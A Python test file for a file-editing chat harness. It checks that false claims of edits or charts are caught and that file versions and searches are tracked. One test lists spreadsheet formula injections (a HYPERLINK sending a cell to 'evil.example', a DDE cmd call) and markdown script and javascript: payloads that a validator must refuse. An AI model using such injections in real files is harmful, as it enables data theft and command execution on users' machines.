"""Faults an independent check found in the work on files in the chat (ADR-252, ADR-230 §22).

Software checks only: the model's steps and CORE's closed answers are scripted.
"""

import asyncio
import json
from types import SimpleNamespace
from uuid import uuid4

import pytest

from apps.harness import cut_files, document_tools, request_intent, routes
from apps.harness.code_tool import ToolResult
from src.application.services import cost_sheet, plan_wording
from src.application.services.courtesy import may_be_courtesy
from src.application.services.created_files import newest_versions
from src.application.services.creation_intent import agreed_offer
from src.application.services.file_claim_guard import chart_claim_notice
from src.application.services.file_turn_answer import NO_FILE_STATUS, decide_guarded
from src.application.services.file_turn_route import orders_edit
from src.application.services.tool_registry import ToolRegistry
from src.infrastructure.generated_output import GeneratedOutputError, verify_text_copy
from test_cost_sheet import bill, item, planned, row
from test_cut_files import asking
from test_earlier_files import FILE_ID, Wide, attached, block_of, body
from test_full_window import text_of, window  # noqa: F401
from test_o3_cut_steps import Tools, answer, call, run, step
from test_o3_loop import core  # noqa: F401
from test_text_edit_tool import Planner, edit_file, plain_checks  # noqa: F401
from tests.test_agent_create_tools import agent_client
from tests.test_agent_create_tools import answer as says
from tests.test_agent_file_code import (
    FakeRunner,
    Recorder,
    content_frames,
    fake_plan,
    registry_for,
    store,
    turn,
    upload,
)
from tests.test_file_turn_answer import plan_run, stored
from tests.test_file_turn_faults import facts, request_with

__all__ = ["core", "plain_checks", "store", "window"]

COPY = "a - bản sửa.xlsx"


def edit_of(source, copy):
    """The observation of one stored edit of ``source``."""
    made = plan_run(files=[stored(copy, copy)])
    made.display["source"] = source
    return made


# --- 1: only the edited file gives way to its copy -------------------------------------------------


def two_files():
    return facts([edit_of("a.xlsx", COPY)], inputs=("a.xlsx", "b.xlsx"))


def test_a_claim_about_another_file_is_not_given_the_name_of_the_copy():
    for text in (
        "Đã đổi ngày trong a.xlsx. Đã đổi ngày trong b.xlsx.",
        "Tôi đã đổi ngày họp trong b.xlsx thành 5/1.",
    ):
        assert decide_guarded(text, two_files()).policy == "replaced"
    right = decide_guarded("Đã đổi ngày trong a.xlsx.", two_files())
    assert right.policy == "appended"
    assert right.text.startswith(f"Đã đổi ngày trong {COPY}.")


def test_a_file_the_figures_come_from_keeps_its_name():
    said = "Đã cập nhật số liệu theo data.xlsx."
    known = facts(
        [edit_of("bao-cao.docx", "bao-cao - bản sửa.docx")],
        inputs=("bao-cao.docx", "data.xlsx"),
    )
    shown = decide_guarded(said, known)
    assert shown.policy == "appended" and shown.text.startswith(said)
    # "a.xlsx" is the end of "data.xlsx" and still another file.
    known = facts([edit_of("a.xlsx", COPY)], inputs=("a.xlsx", "data.xlsx"))
    assert decide_guarded(said, known).text.startswith(said)


def test_two_edits_each_name_their_own_copy():
    known = facts(
        [edit_of("a.xlsx", COPY), edit_of("b.xlsx", "b - bản sửa.xlsx")],
        inputs=("a.xlsx", "b.xlsx"),
    )
    shown = decide_guarded("Đã sửa a.xlsx. Đã sửa b.xlsx.", known)
    assert shown.text.startswith(f"Đã sửa {COPY}. Đã sửa b - bản sửa.xlsx.")


# --- 2: an edit that never ran ---------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "Đã thêm dòng tổng vào a.xlsx.",
        "Đã cập nhật a.xlsx.",
        "Đã cập nhật ô B3 của a.xlsx thành 12.",
        "Đã sửa xong, bạn tải tệp ở trên.",
        "Đã thêm dòng Bảo vệ vào bảng.",
        "Mình đã sửa lại ô B3 rồi nhé.",
    ],
)
def test_an_edit_that_never_ran_is_told_without_edit_words_in_the_message(text):
    told = decide_guarded(text, facts(inputs=("a.xlsx",), file_asked=False))
    assert NO_FILE_STATUS in told.text


@pytest.mark.parametrize(
    "text",
    [
        "Công ty đã cập nhật giá thuê từ tháng 3.",
        "Theo ghi chú, chủ nhà đã sửa mái và đã thay khóa.",
        "Tổng là 42.",
        "Tôi chưa sửa tệp nào.",
    ],
)
def test_what_a_file_reports_is_no_claim_of_the_assistant(text):
    question = facts(inputs=("a.xlsx",), file_asked=False)
    assert decide_guarded(text, question).text == text


OFFER = "Bạn có muốn tôi thêm dòng tổng vào a.xlsx không?"


def file_chat(
    auth_settings, tmp_path, monkeypatch, said, steps, wants, before=OFFER, copy=COPY
):
    """(shown text, edits, what CORE was asked) of a turn that goes on a chat with a.xlsx."""
    asked = []

    async def ask(inference, kind, question, schema, data):
        asked.append((kind, data))
        return {"wants": wants} if kind in ("change", "nothing") else None

    monkeypatch.setattr(request_intent, "ask", ask)
    plans = fake_plan(monkeypatch, copy)
    client, inference = agent_client(tmp_path, monkeypatch, steps)
    recorder = Recorder(inference)
    with client:
        client.app.state.code_runner = FakeRunner()
        kept = upload(
            client.app.state.artifact_store, auth_settings["principals"][0], "a.xlsx"
        )
        response = turn(
            client,
            auth_settings,
            [
                {"role": "user", "content": "Tệp này có gì?"},
                {"role": "assistant", "content": before},
                {"role": "user", "content": said},
            ],
            conversation_file_ids=[kept["id"]],
        )
    assert response.status_code == 200, response.text
    return "".join(content_frames(response.text)), plans, asked, recorder


def test_http_an_agreed_edit_the_model_only_claimed_is_run(
    auth_settings, tmp_path, monkeypatch
):
    claim = "Đã thêm dòng tổng vào a.xlsx."
    text, plans, asked, _ = file_chat(
        auth_settings,
        tmp_path,
        monkeypatch,
        "Có, làm đi",
        [says(claim), says(claim), says("Đã thêm dòng tổng.")],
        "change_file",
    )
    assert [args["source"] for args, _ in plans] == ["a.xlsx"]
    assert COPY in text
    # CORE reads the offer: the reply alone says nothing.
    assert asked[0][1] == {"user_message": "Có, làm đi", "assistant_before": OFFER}


def test_http_a_claimed_edit_nobody_wanted_is_told(
    auth_settings, tmp_path, monkeypatch
):
    text, plans, asked, _ = file_chat(
        auth_settings,
        tmp_path,
        monkeypatch,
        "Số ở ô B3 lạ quá",
        [says("Đã cập nhật ô B3 của a.xlsx thành 12.")],
        "other",
        before="B3 là 10.",
    )
    # Whether the message needs a program is asked too: nothing in its words tells.
    assert not plans and [kind for kind, _ in asked] == ["program", "change"]
    assert NO_FILE_STATUS in text


# --- 3: an agreement is read with its offer --------------------------------------------------------


def test_the_question_about_a_change_holds_the_end_of_the_answer_before(monkeypatch):
    seen = []

    async def ask(inference, kind, question, schema, data):
        seen.append(data)
        return {"wants": "change_file"}

    monkeypatch.setattr(request_intent, "ask", ask)
    long = "x" * 5000 + OFFER
    assert asyncio.run(request_intent.wants_change(None, "Ừ", long)) is True
    assert seen[0]["assistant_before"].endswith(OFFER)
    assert len(seen[0]["assistant_before"]) == request_intent.BEFORE_CHARS
    asyncio.run(request_intent.wants_change(None, "Ừ"))
    assert seen[1] == {"user_message": "Ừ"}


@pytest.mark.parametrize(
    ("said", "before", "agreed"),
    [
        ("Có, làm đi", f"B3 là 10. {OFFER}", True),
        ("co, lam di", OFFER, True),
        ("Có, làm đi", "B3 là 10.", False),
        ("Tệp này có mấy dòng?", OFFER, False),
        ("Có, làm đi", None, False),
    ],
)
def test_only_an_agreement_takes_over_the_words_of_the_offer(said, before, agreed):
    words = agreed_offer(said, before)
    assert ("thêm dòng tổng vào a.xlsx" in words) is agreed
    assert "b3 là 10" not in words


# --- 4 and 9: which files an edit opens ------------------------------------------------------------


def opened(store, owner, chat):  # noqa: F811
    return [
        item.name
        for item in routes.turn_file_code_inputs(request_with(store), owner, chat)
    ]


def edited_copy(store, owner, name, content=b"PK"):  # noqa: F811
    return store.put(owner, content, name=name, kind="artifacts")["id"]


def test_a_second_edit_of_a_code_file_starts_from_the_first_copy(store):  # noqa: F811
    owner = uuid4()
    kept = upload(store, owner, "tinh_luong.py", b"a = 1\n")["id"]
    copy = edited_copy(store, owner, "tinh_luong - bản sửa.py", b"a = 2\n")
    fields = dict(conversation_file_ids=[kept], conversation_artifact_ids=[copy])
    for said in ("Thêm hàm in báo cáo lương", "Sửa lỗi chia cho 0"):
        assert opened(store, owner, body(said, **fields)) == ["tinh_luong - bản sửa.py"]
    # The user may still ask for the first version, and a file a program made is no version.
    first = opened(store, owner, body("Sửa bản gốc tinh_luong.py", **fields))
    assert "tinh_luong.py" in first
    made = edited_copy(store, owner, "tinh_luong - kết quả.py", b"b\n")
    fields["conversation_artifact_ids"] = [made]
    said = "Thêm hàm in báo cáo lương"
    assert opened(store, owner, body(said, **fields)) == ["tinh_luong.py"]


def test_a_code_file_older_than_ten_others_can_still_be_edited(store):  # noqa: F811
    owner = uuid4()
    code = upload(store, owner, "tinh_luong.py", b"a = 1\n")["id"]
    new = [upload(store, owner, f"moi{n}.docx")["id"] for n in range(10)]
    chat = body(
        "Sửa lỗi trong tệp tinh_luong.py giúp mình.",
        conversation_file_ids=new,
        earlier_files=[{"name": "tinh_luong.py", "content": "a = 1", "file_id": code}],
    )
    names = opened(store, owner, chat)
    assert names[0] == "tinh_luong.py" and len(names) == 10
    # Another edit leaves the order as it was.
    other = chat.model_copy(
        update={"messages": body("Sửa moi3.docx: đổi tên bên A").messages}
    )
    assert "tinh_luong.py" not in opened(store, owner, other)


# --- 5: what is plainly an order -------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "Tóm tắt hợp đồng này, bỏ phần phụ lục.",
        "Tóm tắt bảng này, bỏ dòng đầu.",
        "Dịch ghi chú này, bỏ phần cuối",
        "Chuyển nội dung này thành thơ",
        "Đổi 500 USD sang VND giúp mình",
        "doi 500 dong sang usd",
        "Bỏ qua phần trên, tóm tắt tệp này",
        "Bỏ qua dòng đầu, tóm tắt tệp này",
        "Thêm nữa, tệp này nói về gì vậy bạn",
        "Đổi chủ đề: kể chuyện cười đi",
    ],
)
def test_core_is_asked_unless_the_message_orders_a_change_of_a_part(text):
    assert not orders_edit(text)


@pytest.mark.parametrize(
    "text",
    [
        "Thêm một dòng",
        "Trong bảng, đổi cột Giá thành Đơn giá",
        "Hãy xóa slide 3",
        "xoa slide 3",
        "Add a row for Bob",
    ],
)
def test_a_plain_order_needs_no_question(text):
    assert orders_edit(text)


# --- 6: code in the answer when its file cannot be edited ------------------------------------------


def test_the_new_code_stays_in_the_answer_beside_other_files():
    failed = plan_run()
    failed.display.update(source="tinh_luong.py", writes=False)
    said = "Tệp quá dài nên chưa sửa được. Đoạn đúng là:\n```python\na = 2\n```"
    inputs = ("hop-dong.docx", "tinh_luong.py")
    for known in (
        facts([failed], inputs=inputs, file_asked=True),
        facts(inputs=inputs, file_asked=True, edit_source="tinh_luong.py"),
    ):
        assert known.text_only
    assert "a = 2" in decide_guarded(said, facts([failed], inputs=inputs)).text
    assert not facts(inputs=inputs, edit_source="hop-dong.docx").text_only


@pytest.mark.asyncio
async def test_an_edit_that_is_not_done_names_its_file(store, plain_checks):  # noqa: F811
    result, made = await edit_file(store, Planner(), "a.py", b"a = 1\n" * 6000)
    assert made == [] and result.display["source"] == "a.py"
    assert result.display["not_done"] == "too_long"


# --- 7: a chart that was never drawn ---------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "Mình vẽ xong biểu đồ rồi, bạn xem nhé.",
        "Biểu đồ cột thể hiện doanh thu 10 tháng đã được tạo thành công.",
        "Biểu đồ doanh thu 10 tháng của cửa hàng Tân Lộc đã được vẽ xong.",
        "Tôi đã phân tích dữ liệu và vẽ biểu đồ cột.",
        "Đã chèn biểu đồ cột vào câu trả lời.",
        "Biểu đồ đã được lưu thành ảnh PNG.",
        "Biểu đồ đã hoàn tất.",
    ],
)
def test_a_longer_claim_of_a_chart_is_caught(text):
    assert chart_claim_notice(text).rule == "chart_not_made"


@pytest.mark.parametrize(
    "text",
    [
        "Tôi đã đọc dữ liệu nhưng chưa vẽ được biểu đồ.",
        "Dữ liệu đã đủ để vẽ biểu đồ.",
        "Bạn đã có số liệu, bạn có thể vẽ biểu đồ bằng Excel.",
        "Tôi sẽ vẽ biểu đồ sau khi có đủ số liệu.",
        "Bạn đã muốn vẽ biểu đồ cột phải không?",
    ],
)
def test_a_chart_still_to_be_drawn_is_no_claim(text):
    assert chart_claim_notice(text) is None


# --- 8 and 12: what counts as searched -------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize("file_code", [False, True])
@pytest.mark.parametrize(
    ("status", "code", "whole"),
    [("completed", 0, True), ("failed", 1, False), ("timeout", None, False)],
)
async def test_a_program_that_failed_has_not_searched_its_files(
    store,  # noqa: F811
    monkeypatch,
    file_code,
    status,
    code,
    whole,
):
    async def ran(*args, **options):
        return ToolResult("x", (), display={"status": status, "exit_code": code})

    monkeypatch.setattr("apps.harness.code_tool.run_code_tool", ran)
    owner = uuid4()
    kept = upload(store, owner, "so-lieu.csv", b"a,b\n1,2\n")["id"]
    chat = body("Tính tổng", conversation_file_ids=[kept])
    inputs = routes.turn_code_inputs(request_with(store), owner, chat)
    registry = registry_for(
        FakeRunner(), store, owner, inputs, file_code=file_code, code_requested=True
    )
    await registry.execute("code.run", {"code": "x=(", "files": [inputs[0].id]})
    assert registry.opened_files == {kept}
    assert (kept in registry.searched_files) is whole


def reader_of(store, owner, name, data):  # noqa: F811
    kept = upload(store, owner, name, data)["id"]
    registry = ToolRegistry(SimpleNamespace(), owner, store=store)

    def read(start, end=None):
        args = {"file_id": kept, "start": start} | ({"end": end} if end else {})
        asyncio.run(registry.execute("file.read_range", args))
        return kept in registry.searched_files

    return kept, registry, read


@pytest.mark.parametrize(
    ("words", "whole"), [("ERROR|INFO", True), ("INFO|dòng", False), ("INFO", False)]
)
def test_a_common_word_beside_a_rare_one_does_not_mark_the_file(store, words, whole):  # noqa: F811
    """log-1: both ERROR lines were shown and the note still said that text may be missing."""
    log = "".join(f"dòng {n} INFO\n" for n in range(2000)) + "ERROR cuối\n"
    kept, registry, _ = reader_of(store, uuid4(), "may-chu.log", log.encode())
    asyncio.run(registry.execute("file.grep", {"file_id": kept, "pattern": words}))
    assert registry.opened_files == {kept}
    assert (kept in registry.searched_files) is whole


def test_a_few_lines_read_are_no_search_of_the_file(store):  # noqa: F811
    log = "".join(f"dòng {n} INFO\n" for n in range(20000)) + "ERROR cuối\n"
    kept, registry, read = reader_of(store, uuid4(), "may-chu.log", log.encode())
    assert read(1, 5) is False and registry.opened_files == {kept}
    assert read(19990) is False


def test_the_reads_of_a_turn_count_together(store):  # noqa: F811
    text = "".join(f"dòng {n}\n" for n in range(1, 31)).encode()
    _, _, read = reader_of(store, uuid4(), "a.log", text)
    assert [read(1, 10), read(21, 30), read(11, 20)] == [False, False, True]
    _, _, read = reader_of(store, uuid4(), "b.log", text)
    assert read(1) is True
    # The rest of one endless line is not shown, so it was not read.
    _, _, read = reader_of(store, uuid4(), "c.json", b'{"a": "' + b"x" * 200000 + b'"}')
    assert read(1) is False


# --- 10: a file made from an upload is not its newer version ---------------------------------------


def test_an_extract_does_not_hide_the_whole_upload(store):  # noqa: F811
    owner = uuid4()
    kept = upload(store, owner, "ban-hang.csv", b"a,b\n1,2\n3,4\n")["id"]
    for name in ("ban-hang.csv", "ban-hang - kết quả.csv"):
        made = edited_copy(store, owner, name, b"a,b\n1,2\n")
        chat = body(
            "Tính tổng tiền cả năm",
            conversation_file_ids=[kept],
            conversation_artifact_ids=[made],
        )
        inputs = routes.turn_code_inputs(request_with(store), owner, chat)
        assert [str(item.file_id) for item in inputs] == [kept, made]
        assert inputs[0].name == "ban-hang.csv"


def test_only_an_edited_copy_replaces_its_upload():
    def left(made):
        rows = [(2, "artifacts", made), (1, "files", "a.csv")]
        return [row[0] for row in newest_versions(rows, "Tính tổng")]

    assert left("a - bản sửa.csv") == left("a - bản sửa 2.csv") == [2]
    assert left("a - kết quả.csv") == [2, 1]
    assert left("a - kết quả - bản sửa.csv") == [2, 1]


# --- 11: what a copy adds to a file that was refused already ---------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("suffix", "source", "added", "fine"),
    [
        ("csv", "ten,tien\na,1\nTong,=B2\n", "x,=SUM(B2:B9)\n", True),
        ("csv", "ten,tien\na,- giảm giá\n", "b,- giảm thêm\n", True),
        (
            "csv",
            "ten,tien\na,1\nTong,=B2\n",
            'x,"=HYPERLINK(""http://evil.example/?x=""&B2,""x"")"\n',
            False,
        ),
        ("csv", "ten,tien\nTong,=B2\n", "x,=cmd|'/C calc'!A0\n", False),
        ("csv", "ten,tien\nTong,=B2\n", "x,=WEBSERVICE(B2)\n", False),
        ("md", "# A\n\n<b>a</b>\n", "\n<b>c</b> và chữ\n", True),
        ("md", "# A\n\n<b>a</b>\n", "\n<script>fetch('x')</script>\n", False),
        ("md", "<script>a()</script>\n", "\n<script>fetch('x')</script>\n", False),
        ("md", "# A\n\n<b>a</b>\n", "\n[x](javascript:alert)\n", False),
        ("md", "# A\n\n<b>a</b>\n", "\n```html\n<i>mẫu</i>\n```\n", True),
    ],
)
async def test_a_copy_adds_nothing_its_check_refuses(
    plain_checks,  # noqa: F811
    suffix,
    source,
    added,
    fine,
):
    copy = (source + added).encode()
    if fine:
        await verify_text_copy(copy, suffix, source.encode())
    else:
        with pytest.raises(GeneratedOutputError):
            await verify_text_copy(copy, suffix, source.encode())


# --- 13: a source is folded once -------------------------------------------------------------------


def test_the_checks_of_a_file_fold_each_source_once(monkeypatch):
    from src.application.services import source_words

    folded = []

    def fold(text):
        folded.append(len(text))
        return text.lower()

    monkeypatch.setattr(source_words, "fold", fold)
    source_words.source_fold.cache_clear()
    plan_wording._source_words.cache_clear()
    source = "Tổ dân phố 5, số 12 đường A. " * 400
    for number in range(50):
        plan_wording.with_open_contacts(f"Địa chỉ: số {number} đường B", source)
        plan_wording.without_false_committee(f"Đoạn {number}", source)
    source_words.source_fold.cache_clear()
    plan_wording._source_words.cache_clear()
    assert folded == [len(source)]


# --- 14: figures of a file that is not needed ------------------------------------------------------


def test_a_rate_of_a_file_that_is_not_needed_stays_out(monkeypatch):
    request = (
        "Lập bảng dự toán tiệc sinh nhật: bánh 500.000 đồng, trang trí 300.000 đồng"
    )
    made = bill(
        [item("Bánh", amount=500000), item("Trang trí", amount=300000)],
        [row("tax", "Thuế VAT", rate=10), row("total", "Tổng cộng")],
    )
    other = "Kho số 9: 18.500.000 đồng, thuế VAT 10%"
    original = document_tools.template_source
    monkeypatch.setattr(
        document_tools,
        "template_source",
        lambda one, files=True: original(one, files) + ("\n" + other if files else ""),
    )
    built, _ = planned(monkeypatch, request, made)
    assert "VAT" not in json.dumps(built[0], ensure_ascii=False)
    assert cost_sheet.asked_rates(other)


# --- 15: the question about two files is about the user's words ------------------------------------


@pytest.mark.asyncio
async def test_core_hears_the_user_after_a_reminder_of_the_host(core):  # noqa: F811
    heard, said = [], "Tạo tệp Word tóm tắt hai tệp trên."

    async def one_file(text, tool):
        heard.append(text)
        return True

    calls = [
        call("doc.create_docx", json.dumps({"request": part}))
        for part in ("Hop dong", "Bao gia")
    ]
    for number, one in enumerate(calls):
        one["id"] = f"call_{number}"
    tools = Tools(core["executed"], {"doc.create_docx": "A"})
    tools.creation = SimpleNamespace(requested=frozenset({"docx"}))
    await run(
        core,
        tools,
        answer("Tôi sẽ tạo tệp."),
        step(*calls),
        answer("Đã tạo tệp."),
        messages=[{"role": "user", "content": said}],
        loop={"one_file": one_file},
    )
    assert len(core["bodies"]) == 3 and heard == [said]


# --- 16: thanks in more words ----------------------------------------------------------------------

THANKS = [
    "Ok cảm ơn nhé",
    "Tuyệt vời, cảm ơn bạn!",
    "Cảm ơn, hay quá",
    "Cảm ơn bạn, vậy là đủ rồi",
    "Được rồi, cảm ơn",
]


@pytest.mark.parametrize("said", THANKS)
@pytest.mark.parametrize("nothing", [True, False, None])
def test_core_says_whether_a_message_only_thanks(
    store,  # noqa: F811
    monkeypatch,
    said,
    nothing,
):
    async def ask(inference, kind, question, schema, data):
        assert kind == "nothing" and data["assistant_before"] == "Đã đọc xong tệp."
        if nothing is None:
            return None
        return {"wants": "nothing" if nothing else "something"}

    monkeypatch.setattr(request_intent, "ask", ask)
    owner = uuid4()
    kept = upload(store, owner, "hop-dong.docx")["id"]
    old = [{"name": "cu.txt", "content": "nội dung cũ"}]
    chat = body(said, conversation_file_ids=[kept], earlier_files=old)
    options = {"evidence": routes.turn_evidence(chat)}
    service = SimpleNamespace(inference=None)
    asyncio.run(routes.settle_courtesy(chat, service, options))
    assert opened(store, owner, chat) == ([] if nothing else ["hop-dong.docx"])
    assert len(options["evidence"]) == (0 if nothing else 1)
    assert bool(routes.earlier_files(chat)) is not bool(nothing)


@pytest.mark.parametrize(
    "said",
    ["Cảm ơn, đổi tên bên A thành An", "Cảm ơn, còn điều 5 thì sao?", "Có, làm đi"],
)
def test_core_is_not_asked_about_a_message_that_wants_something(monkeypatch, said):
    async def ask(*args):
        raise AssertionError("asked")

    monkeypatch.setattr(request_intent, "ask", ask)
    chat = body(said, earlier_files=[{"name": "cu.txt", "content": "cũ"}])
    chat.messages[-2].content = OFFER
    asyncio.run(routes.settle_courtesy(chat, SimpleNamespace(inference=None), {}))
    assert routes.earlier_files(chat)


def test_a_long_message_is_never_taken_for_thanks():
    assert not may_be_courtesy(
        "Cảm ơn bạn. " + "Hợp đồng ghi rằng bên A trả tiền. " * 5
    )
    assert not may_be_courtesy("Tổng tiền của cả năm trong bảng")


# --- 17 and 18: what the user is told ---------------------------------------------------------------


def test_the_stream_drops_a_searched_attachment_without_earlier_files():
    chat = body(attachments=[{"name": "a.log", "content": "x", "file_id": FILE_ID}])
    agent = SimpleNamespace(observations=[], searched_files={FILE_ID})
    frame = routes.chat_tools.sse(
        {"shortened": [{"index": 0}], "preset": "fast"}, event="context"
    )
    assert b"shortened" in routes.with_earlier_told(frame, chat)
    assert b"shortened" not in routes.with_earlier_told(frame, chat, agent)


@pytest.mark.asyncio
async def test_a_block_that_was_left_out_counts_as_unread(window):  # noqa: F811
    # Ten files the block holds whole, whose names alone find no room.
    names = [f"{number} {'tên dài ' * 30}.txt" for number in range(10)]
    block = block_of(
        *({"name": name, "content": "đủ", "file_id": FILE_ID} for name in names)
    )
    assert cut_files.cut_files([block]) == []
    reports = []
    original = window["inference"].agent_call

    async def agent_call(*args, **options):
        reply = await original(*args, **options)
        reports.append(reply[2])
        return reply

    window["inference"].agent_call = agent_call
    await run(
        window,
        Wide(window["executed"], text="kết quả " + "b" * 7000),
        step(call("web.search", '{"query": "a"}')),
        step(call("web.search", '{"query": "b"}')),
        answer(),
        evidence=[attached("a.txt", 40000), block],
        messages=[{"role": "user", "content": "Tóm tắt: " + "a" * 4 * 28000}],
        preset="fast",
    )
    assert "[File 1]" not in text_of(window["bodies"][-1])
    found = cut_files.cut_files([block], reports[-1])
    assert len(found) == 10


def test_a_file_read_in_part_is_still_to_be_searched(store, monkeypatch):  # noqa: F811
    asking(monkeypatch, "rest_needed")
    log = "".join(f"dòng {n} INFO\n" for n in range(20000)) + "ERROR cuối\n"
    kept, registry, read = reader_of(store, uuid4(), "may-chu.log", log.encode())
    read(1, 5)
    old = {"name": "may-chu.log", "content": "dòng 0", "file_id": kept, "cut": True}
    check = cut_files.CutFileCheck(None, [block_of(old)], "Lỗi cuối cùng?")
    found = asyncio.run(check.to_search("Không có lỗi.", {}, registry.searched_files))
    assert found == [("may-chu.log", kept, "ERROR")]
    assert check.told_for(registry.searched_files) == {("earlier", 0)}
